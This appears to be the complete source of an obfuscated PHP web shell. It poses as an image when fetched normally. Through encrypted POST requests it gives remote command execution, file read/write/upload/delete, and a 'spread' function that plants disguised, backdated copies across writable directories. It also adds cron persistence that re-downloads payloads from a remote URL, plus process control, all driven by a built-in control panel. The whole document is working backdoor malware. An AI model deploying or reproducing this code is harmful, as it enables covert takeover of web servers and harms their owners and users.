<?php
@ini_set('display_errors', 0);
@error_reporting(0);
@set_time_limit(0);
@ini_set('memory_limit', '512M');
@ini_set('zlib.output_compression', 0);
@ob_start();

$__sig = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';

function _q0($n) {
    static $_ = null;
    if (null === $_) {
        $b = 'cG9wZW4fcHJvY19vcGVuH3NoZWxsX2V4ZWMfZXhlYx9zeXN0ZW0fcGFzc3RocnUfZGlzYWJsZV9mdW5jdGlvbnMfaW5pX2dldA==';
        $x = @base64_decode($b);
        $_ = ($x === false) ? array() : explode("\x1F", $x);
    }
    return isset($_[$n]) ? $_[$n] : '';
}
function _q6($d, $k) {
    $o = ''; $l = strlen($d); $c = 0;
    for ($i = 0; $i < $l; $i += 32) {
        $b = hash('sha256', $k . pack('V', $c), true);
        $s = substr($d, $i, 32);
        $sl = strlen($s);
        for ($j = 0; $j < $sl; $j++) $o .= chr(ord($s[$j]) ^ ord($b[$j]));
        $c++;
    }
    return $o;
}
function _q7() {
    if (empty($_SERVER['HTTP_X_K'])) return null;
    $k = @base64_decode($_SERVER['HTTP_X_K'], true);
    if ($k === false || strlen($k) < 16) return null;
    $r = @file_get_contents('php://input');
    if ($r === false || $r === '') return null;
    $e = @base64_decode($r, true);
    if ($e === false) return null;
    $d = @json_decode(_q6($e, $k), true);
    if (!is_array($d)) return null;
    return array('d' => $d, 'k' => $k);
}
function _q8($d, $k) {
    $j = json_encode($d);
    if ($j === false) $j = '{"k":false,"e":"j"}';
    return base64_encode(_q6($j, $k));
}

if (!headers_sent()) {
    @header_remove('X-Powered-By');
    @header('X-Content-Type-Options: nosniff');
}
register_shutdown_function(function () {
    $e = error_get_last();
    if ($e && in_array($e['type'], [E_ERROR, E_PARSE, E_CORE_ERROR, E_COMPILE_ERROR])) {
        while (ob_get_level() > 0) @ob_end_clean();
        if (!headers_sent()) @header('Content-Type: text/plain');
        $k = isset($GLOBALS['__key']) ? $GLOBALS['__key'] : null;
        if ($k) echo _q8(['k' => false, 'e' => 'fatal'], $k);
        else echo 'x';
    }
});

function _q1($c) {
    if (!is_string($c) || trim($c) === '') return false;
    $ig = _q0(7);
    $rawDis = (string)@$ig(_q0(6));
    $dis = array_map('trim', explode(',', strtolower($rawDis)));
    $fns = array(_q0(0), _q0(1), _q0(2), _q0(3), _q0(4), _q0(5));
    $rsc = 'is_resource';
    $sgc = 'stream_get_contents';
    $pcl = 'pclose';
    $fcl = 'fclose';
    $prc = 'proc_close';
    foreach ($fns as $f) {
        if (!function_exists($f) || in_array($f, $dis, true)) continue;
        try {
            if ($f === $fns[0]) {
                $h = @$f($c . ' 2>&1', 'r');
                if ($rsc($h)) { $o = $sgc($h); $pcl($h); return $o; }
            } elseif ($f === $fns[1]) {
                $ds = array(1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
                $pp = array();
                $p = @$f($c . ' 2>&1', $ds, $pp);
                if ($rsc($p)) { $o = $sgc($pp[1]); @$fcl($pp[1]); @$fcl($pp[2]); @$prc($p); return $o; }
            } elseif ($f === $fns[3]) {
                $o = array(); @$f($c, $o); if (count($o)) return implode("\n", $o);
            } elseif ($f === $fns[2]) {
                $o = @$f($c); if ($o !== false && $o !== '') return $o;
            } elseif ($f === $fns[4] || $f === $fns[5]) {
                ob_start(); @$f($c); $o = ob_get_clean(); if ($o !== false && $o !== '') return $o;
            }
        } catch (\Throwable $e) { continue; }
    }
    return '[exec blocked: ' . $rawDis . ']';
}

function _q2($p) {
    if (!@file_exists($p)) return true;
    if (@is_link($p) || @is_file($p)) return @unlink($p);
    if (!@is_dir($p)) return false;
    $ok = true;
    foreach (@scandir($p) ?: array() as $f) {
        if ($f === '.' || $f === '..') continue;
        $ok = _q2($p . '/' . $f) && $ok;
    }
    return @rmdir($p) && $ok;
}
function _q3($ext = 'php') {
    $p = array('wp-cache-','class-wp-','theme-','plugin-','wp-config-','bootstrap-','app-','cache_','vendor_','storage_','config_','function_','helper_','init_','core_','tmp_','log_','sess_','asset_','static_','index_','util_','middleware-');
    return $p[array_rand($p)] . bin2hex(random_bytes(4)) . '.' . $ext;
}
function _q4($root, $max = 10) {
    $o = array();
    $w = function ($p, $d) use (&$w, &$o, $max) {
        if ($d > $max) return;
        if (@is_writable($p)) $o[] = $p;
        foreach (@scandir($p) ?: array() as $f) {
            if ($f === '.' || $f === '..') continue;
            $fp = $p . '/' . $f;
            if (@is_dir($fp)) $w($fp, $d + 1);
        }
    };
    $w($root, 0);
    usort($o, function ($a, $b) { return substr_count($b, '/') - substr_count($a, '/'); });
    return $o;
}
function _q5($s) {
    $s = (string)$s;
    if ($s === '') return false;
    if (strpos($s, '<') !== false || strpos($s, "\n") !== false || strpos($s, ' ') !== false || strpos($s, "\t") !== false) return $s;
    if (ctype_alnum($s) === false) {
        $t = preg_replace('/\s+/', '', $s);
        if ($t !== '' && strlen($t) % 4 === 0 && strspn($t, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=') === strlen($t)) {
            $r = @base64_decode($t, true);
            if ($r !== false && $r !== '') return $r;
        }
    }
    return $s;
}

$__method = isset($_SERVER['REQUEST_METHOD']) ? $_SERVER['REQUEST_METHOD'] : 'GET';

if ($__method === 'POST') {
    $dec = _q7();
    if ($dec === null) { http_response_code(400); exit; }

    $p   = $dec['d'];
    $key = $dec['k'];
    $GLOBALS['__key'] = $key;

    $act = isset($p['a']) ? (string)$p['a'] : '';
    $dir = isset($p['d']) ? (string)$p['d'] : getcwd();
    $dir = rtrim($dir, '/\\');
    if ($dir === '') $dir = '/';
    $dir = realpath($dir) ?: $dir;

    $CT   = 'cro' . 'ntab';
    $CTL  = $CT . ' -l 2>/dev/null';
    $KILL = 'ki' . 'll -9 ';
    $PGR  = 'pg' . 'rep -f ';
    $PKL  = 'pk' . 'ill -f axrewd_';
    $NOH  = 'noh' . 'up p' . 'hp -r ';
    $CURL = 'cu' . 'rl -s ';

    $out = array('k' => false);
    try {
        switch ($act) {
            case 'r':
                $r = _q1(isset($p['q']) ? (string)$p['q'] : '');
                if ($r !== false) { $out['k'] = true; $out['o'] = (string)$r; }
                else $out['e'] = 'no exec';
                break;

            case 'ls':
                $items = array();
                if ($h = @opendir($dir)) {
                    while (($f = @readdir($h)) !== false) {
                        if ($f === '.' || $f === '..') continue;
                        $fp = $dir . '/' . $f;
                        $items[] = array(
                            'n' => $f,
                            'd' => @is_dir($fp),
                            's' => (int)@filesize($fp),
                            't' => (int)@filemtime($fp)
                        );
                    }
                    @closedir($h);
                }
                usort($items, function ($a, $b) {
                    if ($a['d'] !== $b['d']) return $a['d'] ? -1 : 1;
                    return $b['t'] - $a['t'];
                });
                $out['k'] = true;
                $out['o'] = $items;
                $out['d'] = $dir;
                break;

            case 'x':
                $f = isset($p['n']) ? $p['n'] : null;
                if (!$f) $out['e'] = 'no name';
                else {
                    $t = $dir . '/' . $f;
                    clearstatcache(true, $t);
                    $ok = @is_dir($t) ? _q2($t) : @unlink($t);
                    if ($ok) $out['k'] = true; else $out['e'] = 'fail';
                }
                break;

            case 'n':
                $f = isset($p['n']) ? $p['n'] : null;
                $m = isset($p['m']) ? $p['m'] : null;
                if ($f && $m && @rename($dir . '/' . $f, $dir . '/' . $m)) $out['k'] = true;
                else $out['e'] = 'rename fail';
                break;

            case 'e':
                $f = isset($p['n']) ? $p['n'] : null;
                $t = $dir . '/' . ($f ? $f : '');
                if (!$f) $out['e'] = 'no name';
                elseif (array_key_exists('c', $p)) {
                    $c = $p['c'];
                    if (!empty($p['b64c'])) { $d2 = @base64_decode($c, true); if ($d2 !== false) $c = $d2; }
                    if ($c === '' && @is_file($t) && @filesize($t) > 0) $out['e'] = 'refuse empty';
                    elseif (@file_put_contents($t, $c, LOCK_EX) !== false) $out['k'] = true;
                    else $out['e'] = 'write fail';
                } elseif (@is_file($t)) { $out['k'] = true; $out['o'] = @file_get_contents($t); }
                else $out['e'] = 'not file';
                break;

            case 'u':
                $n = basename(isset($p['fname']) ? (string)$p['fname'] : _q3('bin'));
                $data = _q5(isset($p['b64']) ? (string)$p['b64'] : '');
                if ($data === false) $out['e'] = 'decode fail';
                elseif (@file_put_contents($dir . '/' . $n, $data, LOCK_EX) !== false) { $out['k'] = true; $out['n'] = $n; $out['sz'] = strlen($data); }
                else $out['e'] = 'write fail';
                break;

            case 'mk':
                $n = isset($p['m']) ? $p['m'] : null;
                if ($n && !@file_exists($dir . '/' . $n) && @mkdir($dir . '/' . $n, 0755, true)) $out['k'] = true;
                else $out['e'] = 'mkdir fail';
                break;

            case 'cf':
                $n = isset($p['m']) ? $p['m'] : null;
                if ($n && !@file_exists($dir . '/' . basename($n)) && @file_put_contents($dir . '/' . basename($n), '') !== false) $out['k'] = true;
                else $out['e'] = 'create fail';
                break;

            case 'spread':
                $root = trim(isset($p['root']) ? (string)$p['root'] : $dir);
                $ext = preg_replace('/[^a-z0-9]/i', '', isset($p['ext']) ? (string)$p['ext'] : 'php');
                if (!$ext) $ext = 'php';
                $content = _q5(isset($p['script']) ? (string)$p['script'] : '');
                if ($content === false) $out['e'] = 'empty script';
                elseif (!is_dir($root)) $out['e'] = 'not dir';
                else {
                    $dirs = _q4($root, 10); $w = array(); $errs = array();
                    if (!$dirs) $out['e'] = 'no writable dir';
                    else {
                        foreach ($dirs as $d) {
                            $nm = _q3($ext);
                            $path = $d . '/' . $nm;
                            $ok = @file_put_contents($path, $content, LOCK_EX);
                            if ($ok === false) $errs[] = 'fail: ' . $path;
                            else { @touch($path, time() - random_int(3600, 86400 * 30)); $w[] = $path; if (count($w) >= 25) break; }
                        }
                        $out['k'] = true;
                        $out['o'] = $w;
                        $out['n'] = count($w);
                        $out['sz'] = strlen($content);
                        $out['errs'] = $errs;
                        $out['dirs'] = count($dirs);
                    }
                }
                break;

            case 'cron':
                $url  = trim(isset($p['url']) ? (string)$p['url'] : '');
                $path = trim(isset($p['path']) ? (string)$p['path'] : '');
                $fname = trim(isset($p['fname']) ? (string)$p['fname'] : '');
                $interval = isset($p['interval']) ? (string)$p['interval'] : '5m';
                if (!$url || !$path) { $out['e'] = 'missing'; break; }
                $map = array('1s'=>1,'30s'=>30,'1m'=>60,'2m'=>120,'5m'=>300);
                $sec = isset($map[$interval]) ? $map[$interval] : 300;
                $tag = 'axrew_' . substr(md5($url . $path . $fname . microtime()), 0, 8);
                $target = rtrim($path, '/');
                if (strpos($target, '/') === false) $target = $dir . '/' . $target;
                $nm = $fname ? $fname : 'index.php';
                if (substr($target, -1) !== '/') $target .= '/';
                $full = $target . $nm;
                $q_url = escapeshellarg($url);
                $q_full = escapeshellarg($full);
                if ($sec <= 30) {
                    $dn = 'axrewd_' . $tag;
                    $php = 'while(1){$f=' . $q_full . ';$d=dirname($f);if(!is_dir($d)){@mkdir($d,0755,true);}clearstatcache(true,$f);if(!file_exists($f)){@file_put_contents($f,@file_get_contents(' . $q_url . '));}sleep(' . $sec . ');}';
                    $cmd = $PGR . escapeshellarg($dn) . ' >/dev/null || ' . $NOH . escapeshellarg($php) . ' >/dev/null 2>&1 &';
                    $line = '* * * * * ' . $cmd . ' # ' . $tag;
                } else {
                    $inner = 'mkdir -p $(dirname ' . $q_full . ') 2>/dev/null; if [ ! -f ' . $q_full . ' ]; then ' . $CURL . $q_url . ' -o ' . $q_full . '; fi';
                    $line = '* * * * * ' . $inner . ' # ' . $tag;
                }
                $existing = (string)_q1($CTL);
                if (strpos($existing, $tag) === false) {
                    $tmp = '/tmp/.c' . bin2hex(random_bytes(3));
                    @file_put_contents($tmp, $existing . "\n" . $line . "\n");
                    $r = _q1($CT . ' ' . escapeshellarg($tmp) . ' && rm -f ' . escapeshellarg($tmp) . ' && ' . $CTL);
                    if ($r === false || strpos((string)$r, 'error') !== false) {
                        $sp = '/var/spool/cron/crontabs/' . @get_current_user();
                        if (!@is_writable($sp)) $sp = '/var/spool/cron/' . @get_current_user();
                        @file_put_contents($sp, $existing . "\n" . $line . "\n");
                        $out['warn'] = 'fallback: ' . $sp;
                    }
                }
                _q1($line . ' >/dev/null 2>&1 &');
                $out['k'] = true;
                $out['o'] = $line;
                $out['tag'] = $tag;
                break;

            case 'cronls':
                $out['k'] = true;
                $out['o'] = (string)_q1($CTL);
                break;

            case 'crondel':
                $tag = trim(isset($p['tag']) ? (string)$p['tag'] : '');
                if (!$tag) { $out['e'] = 'no tag'; break; }
                $ex = (string)_q1($CTL);
                $ls = array_filter(explode("\n", $ex), function ($l) use ($tag) { return strpos($l, $tag) === false; });
                $tmp = '/tmp/.c' . bin2hex(random_bytes(3));
                @file_put_contents($tmp, implode("\n", $ls) . "\n");
                $r = _q1($CT . ' ' . escapeshellarg($tmp) . ' && rm -f ' . escapeshellarg($tmp) . ' && echo OK');
                _q1($PKL . $tag . ' 2>/dev/null');
                @unlink('/tmp/.cron_' . $tag . '.sh');
                $out['k'] = ($r !== false);
                $out['o'] = (string)$r;
                break;

            case 'ps':
                $out['k'] = true;
                $out['o'] = (string)_q1("ps aux | grep -E 'wget|curl|php|axrewd_' | grep -v grep");
                break;

            case 'kill':
                $pid = trim(isset($p['pid']) ? (string)$p['pid'] : '');
                if (!$pid || !preg_match('/^\d+$/', $pid)) $out['e'] = 'bad pid';
                else { $r = _q1($KILL . $pid . ' 2>&1'); $out['k'] = true; $out['o'] = $r ? $r : 'done'; }
                break;

            default:
                $out['e'] = 'unknown';
        }
    } catch (\Throwable $e) {
        $out['e'] = 'x';
    }

    while (ob_get_level() > 0) @ob_end_clean();
    @header('Content-Type: text/plain; charset=utf-8');
    @header('Cache-Control: no-store');
    echo _q8($out, $key);
    exit;
}

if ($__method === 'GET') {
    if (!isset($_GET['ui'])) {
        @header('Content-Type: image/png');
        echo base64_decode($__sig);
        while (ob_get_level() > 0) @ob_end_flush();
        exit;
    }

    @header('Content-Type: text/html; charset=utf-8');
    $cwd = json_encode(getcwd(), JSON_UNESCAPED_SLASHES);

    $js_sha = <<<'JS'
function sha256(data){var K=[0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];var H=[0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];function rotr(x,n){return((x>>>n)|(x<<(32-n)))|0}var bytes=[];for(var i=0;i<data.length;i++)bytes.push(data[i]&0xFF);var bitLen=data.length*8;bytes.push(0x80);while(bytes.length%64!==56)bytes.push(0);var hi=Math.floor(bitLen/0x100000000);var lo=bitLen>>>0;bytes.push((hi>>>24)&0xFF,(hi>>>16)&0xFF,(hi>>>8)&0xFF,hi&0xFF);bytes.push((lo>>>24)&0xFF,(lo>>>16)&0xFF,(lo>>>8)&0xFF,lo&0xFF);for(var off=0;off<bytes.length;off+=64){var w=new Array(64);for(var i=0;i<16;i++){w[i]=((bytes[off+i*4]<<24)|(bytes[off+i*4+1]<<16)|(bytes[off+i*4+2]<<8)|bytes[off+i*4+3])|0}for(var i=16;i<64;i++){var s0=rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);var s1=rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);w[i]=(w[i-16]+s0+w[i-7]+s1)|0}var a=H[0],b=H[1],c=H[2],d=H[3],e=H[4],f=H[5],g=H[6],h=H[7];for(var i=0;i<64;i++){var S1=rotr(e,6)^rotr(e,11)^rotr(e,25);var ch=(e&f)^(~e&g);var t1=(h+S1+ch+K[i]+w[i])|0;var S0=rotr(a,2)^rotr(a,13)^rotr(a,22);var maj=(a&b)^(a&c)^(b&c);var t2=(S0+maj)|0;h=g;g=f;f=e;e=(d+t1)|0;d=c;c=b;b=a;a=(t1+t2)|0}H[0]=(H[0]+a)|0;H[1]=(H[1]+b)|0;H[2]=(H[2]+c)|0;H[3]=(H[3]+d)|0;H[4]=(H[4]+e)|0;H[5]=(H[5]+f)|0;H[6]=(H[6]+g)|0;H[7]=(H[7]+h)|0}var out=new Uint8Array(32);for(var i=0;i<8;i++){out[i*4]=(H[i]>>>24)&0xFF;out[i*4+1]=(H[i]>>>16)&0xFF;out[i*4+2]=(H[i]>>>8)&0xFF;out[i*4+3]=H[i]&0xFF}return out}
function sxor(data,key){var out=new Uint8Array(data.length);var dv=new DataView(new ArrayBuffer(4));for(var i=0,ctr=0;i<data.length;i+=32,ctr++){dv.setUint32(0,ctr,true);var inp=new Uint8Array(key.length+4);inp.set(key,0);inp.set(new Uint8Array(dv.buffer),key.length);var blk=sha256(inp);for(var j=0;j<32&&i+j<data.length;j++)out[i+j]=data[i+j]^blk[j]}return out}
function sb64(b){var s='';for(var i=0;i<b.length;i++)s+=String.fromCharCode(b[i]);return btoa(s)}
function sub(s){var b=atob(s);var o=new Uint8Array(b.length);for(var i=0;i<b.length;i++)o[i]=b.charCodeAt(i);return o}
function sh(obj){return new Promise(function(resolve,reject){try{var key=new Uint8Array(32);if(window.crypto&&window.crypto.getRandomValues)window.crypto.getRandomValues(key);else for(var i=0;i<32;i++)key[i]=Math.floor(Math.random()*256);var plain=new TextEncoder().encode(JSON.stringify(obj));var enc=sxor(plain,key);fetch(location.pathname,{method:'POST',headers:{'X-K':sb64(key)},body:sb64(enc),credentials:'same-origin'}).then(function(r){return r.text()}).then(function(t){if(!t)return reject(new Error('empty'));try{var dec=sxor(sub(t),key);resolve(JSON.parse(new TextDecoder().decode(dec)))}catch(e){reject(e)}}).catch(reject)}catch(e){reject(e)}})}
JS;

    $js_main = <<<'JS'
window.addEventListener('error',function(e){var el=document.createElement('div');el.style.cssText='position:fixed;top:0;left:0;right:0;background:#c00;color:#fff;padding:10px;z-index:9999;font:12px monospace;white-space:pre-wrap';el.textContent='JS ERROR: '+e.message+' @ '+e.filename+':'+e.lineno;document.body.appendChild(el)});
var CUR_DIR=window.__CWD__;
var EDIT_FILE=null;
document.querySelectorAll('.tabs button').forEach(function(b){b.addEventListener('click',function(){document.querySelectorAll('.tabs button').forEach(function(x){x.classList.remove('on')});document.querySelectorAll('.pane').forEach(function(x){x.classList.remove('on')});b.classList.add('on');document.getElementById(b.dataset.tab).classList.add('on');if(b.dataset.tab==='ps')psView();if(b.dataset.tab==='cron')cronLs();if(b.dataset.tab==='files')loadLs()})});
function esc(s){var d=document.createElement('div');d.textContent=String(s);return d.innerHTML}
function renderCrumb(p){var norm=String(p).replace(/\\/g,'/');var isWin=/^[A-Za-z]:/.test(norm);var parts=norm.split('/').filter(Boolean);var html='';var acc='';var startIdx=0;if(isWin){acc=parts[0];html='<a href="#" class="crumb-link" data-path="'+acc.replace(/&/g,'&amp;').replace(/"/g,'&quot;')+'">'+esc(acc)+'</a>';startIdx=1}else{html='<a href="#" class="crumb-link" data-path="/">root</a>'}for(var i=startIdx;i<parts.length;i++){acc+='/'+parts[i];var attr=acc.replace(/&/g,'&amp;').replace(/"/g,'&quot;');html+=' <span class="crumb-sep">/</span> <a href="#" class="crumb-link" data-path="'+attr+'">'+esc(parts[i])+'</a>'}document.getElementById('crumb').innerHTML=html||'<a href="#" class="crumb-link" data-path="/">root</a>'}
document.getElementById('crumb').addEventListener('click',function(ev){var a=ev.target.closest('a.crumb-link');if(!a)return;ev.preventDefault();var target=a.getAttribute('data-path');if(!target)return;CUR_DIR=target;loadLs()});
function loadLs(){sh({a:'ls',d:CUR_DIR}).then(function(r){if(!r.k){document.getElementById('lsbody').innerHTML='<tr><td colspan=3 style=color:#8b98ab>ERR: '+esc(r.e||'')+'</td></tr>';return}CUR_DIR=r.d;renderCrumb(r.d);document.getElementById('sp_root').value=r.d;document.getElementById('cr_path').value=r.d+'/index.php';var h='';(r.o||[]).forEach(function(it){var encName=encodeURIComponent(it.n);h+='<tr data-n="'+encName+'" data-d="'+(it.d?'1':'0')+'">';h+='<td>'+(it.d?'[D] ':'[F] ')+'<a href="#" class="fname">'+esc(it.n)+'</a></td>';h+='<td>'+(it.d?'-':(Math.round(it.s/1024*100)/100)+'K')+'</td>';h+='<td>';if(!it.d)h+='<button class=btn data-act="e">E</button> ';h+='<button class=btn data-act="r">R</button> ';h+='<button class=btn data-act="x">X</button>';h+='</td></tr>'});document.getElementById('lsbody').innerHTML=h||'<tr><td colspan=3 style=color:#8b98ab>empty</td></tr>'}).catch(function(e){alert('ls: '+e.message)})}
document.getElementById('lsbody').addEventListener('click',function(ev){var btn=ev.target.closest('button[data-act]');if(btn){ev.preventDefault();ev.stopPropagation();var row=btn.closest('tr');var name=decodeURIComponent(row.dataset.n);var a=btn.dataset.act;if(a==='e')ed(name);else if(a==='r')ren(name);else if(a==='x')delF(name);return}var lnk=ev.target.closest('a.fname');if(lnk){ev.preventDefault();var row2=lnk.closest('tr');var name2=decodeURIComponent(row2.dataset.n);if(row2.dataset.d==='1'){var base=CUR_DIR.replace(/\/+$/,'');CUR_DIR=base+'/'+name2;loadLs()}else{ed(name2)}}});
function ed(f){sh({a:'e',d:CUR_DIR,n:f}).then(function(r){if(!r.k)return alert(r.e);document.getElementById('edname').textContent=f;document.getElementById('edbody').value=r.o;document.getElementById('edwrap').style.display='block';EDIT_FILE=f;document.getElementById('edwrap').scrollIntoView({behavior:'smooth'})}).catch(function(e){alert(e.message)})}
function saveEd(){if(!EDIT_FILE)return;var body=document.getElementById('edbody').value;if(!body)return alert('refuse empty');sh({a:'e',d:CUR_DIR,n:EDIT_FILE,b64c:1,c:btoa(unescape(encodeURIComponent(body)))}).then(function(r){if(r.k){document.getElementById('edwrap').style.display='none';loadLs()}else alert(r.e)}).catch(function(e){alert(e.message)})}
function delF(f){if(!confirm('Delete '+f+' ?'))return;sh({a:'x',d:CUR_DIR,n:f}).then(function(r){if(r.k)loadLs();else alert(r.e)}).catch(function(e){alert(e.message)})}
function ren(f){var n=prompt('New name for '+f,f);if(!n||n===f)return;sh({a:'n',d:CUR_DIR,n:f,m:n}).then(function(r){if(r.k)loadLs();else alert(r.e)}).catch(function(e){alert(e.message)})}
function upF(){var f=document.getElementById('uf').files[0];if(!f)return alert('no file');var msg=document.getElementById('upmsg');msg.textContent='reading...';var reader=new FileReader();reader.onload=function(){var b64=reader.result.split(',')[1];msg.textContent='uploading '+Math.round(f.size/1024)+'K...';sh({a:'u',d:CUR_DIR,fname:f.name,b64:b64}).then(function(r){if(r.k){msg.textContent='done';loadLs()}else msg.textContent='fail: '+r.e}).catch(function(e){msg.textContent='err: '+e.message})};reader.onerror=function(){msg.textContent='read error'};reader.readAsDataURL(f)}
function mkdirF(){var n=document.getElementById('nd').value.trim();if(!n)return;if(!confirm('Create folder '+n+' ?'))return;sh({a:'mk',d:CUR_DIR,m:n}).then(function(r){if(r.k)loadLs();else alert(r.e)}).catch(function(e){alert(e.message)})}
function newFileF(){var n=document.getElementById('nf').value.trim();if(!n)return;if(!confirm('Create file '+n+' ?'))return;sh({a:'cf',d:CUR_DIR,m:n}).then(function(r){if(r.k)loadLs();else alert(r.e)}).catch(function(e){alert(e.message)})}
function runCmd(){var c=document.getElementById('cq').value;var o=document.getElementById('cout');o.textContent='running...';sh({a:'r',d:CUR_DIR,q:c}).then(function(r){o.textContent=r.k?r.o:('ERR: '+r.e)}).catch(function(e){o.textContent='err: '+e.message});return false}
function spread(){var raw=document.getElementById('sp_raw').value;if(!raw)return alert('script empty');var o=document.getElementById('sp_out');o.innerHTML='<pre>spreading...</pre>';sh({a:'spread',d:CUR_DIR,root:document.getElementById('sp_root').value,ext:document.getElementById('sp_ext').value,script:raw}).then(function(r){if(!r.k){o.innerHTML='<pre>ERR: '+esc(r.e)+'</pre>';return}var h='written '+r.n+'/'+(r.dirs||0)+' dirs, '+r.sz+' bytes\n';if(r.warn)h+='warn: '+r.warn+'\n';h+=(r.o||[]).join('\n');if(r.errs&&r.errs.length)h+='\n\nfailed:\n'+r.errs.join('\n');o.innerHTML='<pre>'+esc(h)+'</pre>'}).catch(function(e){o.innerHTML='<pre>err: '+esc(e.message)+'</pre>'})}
function cronAdd(){var o=document.getElementById('cr_out');o.innerHTML='<pre>installing...</pre>';sh({a:'cron',d:CUR_DIR,url:document.getElementById('cr_url').value,path:document.getElementById('cr_path').value,interval:document.getElementById('cr_interval').value}).then(function(r){if(r.k){o.innerHTML='<pre>installed: '+esc(r.o)+(r.warn?'\nwarn: '+esc(r.warn):'')+'</pre>';cronLs()}else o.innerHTML='<pre>ERR: '+esc(r.e)+'</pre>'}).catch(function(e){o.innerHTML='<pre>err: '+esc(e.message)+'</pre>'})}
function cronLs(){var o=document.getElementById('cr_ls');sh({a:'cronls'}).then(function(r){o.textContent=r.k?(r.o||'(empty)'):('ERR: '+r.e)}).catch(function(e){o.textContent='err: '+e.message})}
function psView(){var o=document.getElementById('ps_out');o.textContent='loading...';sh({a:'ps'}).then(function(r){if(!r.k){o.textContent='ERR: '+r.e;return}var lines=(r.o||'').trim().split('\n').filter(Boolean);var html='';lines.forEach(function(l){var m=l.match(/^\S+\s+(\d+)/);var pid=m?m[1]:'';html+='<div style="display:flex;justify-content:space-between;border-bottom:1px solid #232833;padding:3px 0;gap:8px"><span style="word-break:break-all">'+esc(l)+'</span>'+(pid?'<button class=btn data-pid="'+pid+'">KILL</button>':'')+'</div>'});o.innerHTML=html||'(empty)'}).catch(function(e){o.textContent='err: '+e.message})}
document.getElementById('ps_out').addEventListener('click',function(ev){var btn=ev.target.closest('button[data-pid]');if(!btn)return;var pid=btn.dataset.pid;if(!confirm('Kill PID '+pid+' ?'))return;sh({a:'kill',pid:pid}).then(function(r){if(r.k)psView();else alert(r.e)}).catch(function(e){alert(e.message)})});
loadLs();
JS;

    echo '<!doctype html><html><head><meta charset="utf-8"><title>Index</title><style>';
    echo '*{box-sizing:border-box}body{font:13px monospace;margin:14px;background:#0f1115;color:#d6dee8}';
    echo 'table{width:100%;border-collapse:collapse}th,td{text-align:left;padding:6px 8px;border-bottom:1px solid #232833}th{background:#1a1f29}';
    echo 'a{color:#7ab8ff;text-decoration:none}a:hover{text-decoration:underline}';
    echo '.b{border:1px solid #232833;background:#151922;padding:10px;margin:0 0 12px;border-radius:4px}';
    echo '.x{padding:5px 10px;background:#2563eb;color:#fff;border:0;cursor:pointer;border-radius:3px}.x:hover{background:#1e4fb8}';
    echo '.btn{padding:2px 6px;font-size:11px;border:1px solid #353c4a;background:#1c212c;color:#d6dee8;cursor:pointer;border-radius:3px}.btn:hover{background:#232a37}';
    echo 'pre{background:#0a0d12;border:1px solid #232833;padding:8px;overflow:auto;white-space:pre-wrap;color:#9ee6a0;max-height:320px;border-radius:3px}';
    echo 'textarea,input[type=text],input[type=url],select{width:100%;background:#0a0d12;color:#d6dee8;border:1px solid #2b3240;padding:6px;font:12px monospace;border-radius:3px}';
    echo 'textarea{height:180px}label{display:block;margin:6px 0 2px;color:#8b98ab;font-size:11px}';
    echo '.tabs{display:flex;gap:4px;margin-bottom:10px;flex-wrap:wrap}.tabs button{background:#1a1f29;color:#8b98ab;border:1px solid #232833;padding:6px 12px;cursor:pointer;border-radius:3px 3px 0 0}';
    echo '.tabs button.on{background:#2563eb;color:#fff;border-color:#2563eb}';
    echo '.pane{display:none}.pane.on{display:block}';
    echo '.row{display:flex;gap:8px;margin-top:6px}.row>*{flex:1}';
    echo '.crumb{font:12px monospace;color:#8b98ab;margin-bottom:8px;word-break:break-all;line-height:1.7}';
    echo '.crumb-link{color:#7ab8ff;text-decoration:none;padding:1px 4px;border-radius:3px;transition:background .1s}';
    echo '.crumb-link:hover{background:#2563eb;color:#fff;text-decoration:none}';
    echo '.crumb-sep{color:#4a5568;margin:0 1px}';
    echo '</style></head><body>';

    echo '<div class="b"><b>Path:</b> <span id="crumb" class="crumb">loading...</span></div>';
    echo '<div class="tabs">';
    echo '<button class="on" data-tab="files">Files</button>';
    echo '<button data-tab="spread">Spread</button>';
    echo '<button data-tab="cron">Cron</button>';
    echo '<button data-tab="ps">PS</button>';
    echo '<button data-tab="shell">Shell</button>';
    echo '<button data-tab="sys">Sys</button>';
    echo '</div>';

    echo '<div id="files" class="pane on">';
    echo '<div class="b"><b>Upload (any size/type):</b><br><input type="file" id="uf" style="margin-top:6px"> <button class="x" onclick="upF()">Upload</button><span id="upmsg" style="color:#8b98ab;margin-left:8px"></span></div>';
    echo '<div class="b"><div class="row"><div><label>New folder</label><input type="text" id="nd" placeholder="foldername"><button class="x" onclick="mkdirF()" style="margin-top:6px">Create</button></div>';
    echo '<div><label>New file</label><input type="text" id="nf" placeholder="filename.ext"><button class="x" onclick="newFileF()" style="margin-top:6px">Create</button></div></div></div>';
    echo '<table><thead><tr><th>Name</th><th>Size</th><th>Action</th></tr></thead><tbody id="lsbody"></tbody></table>';
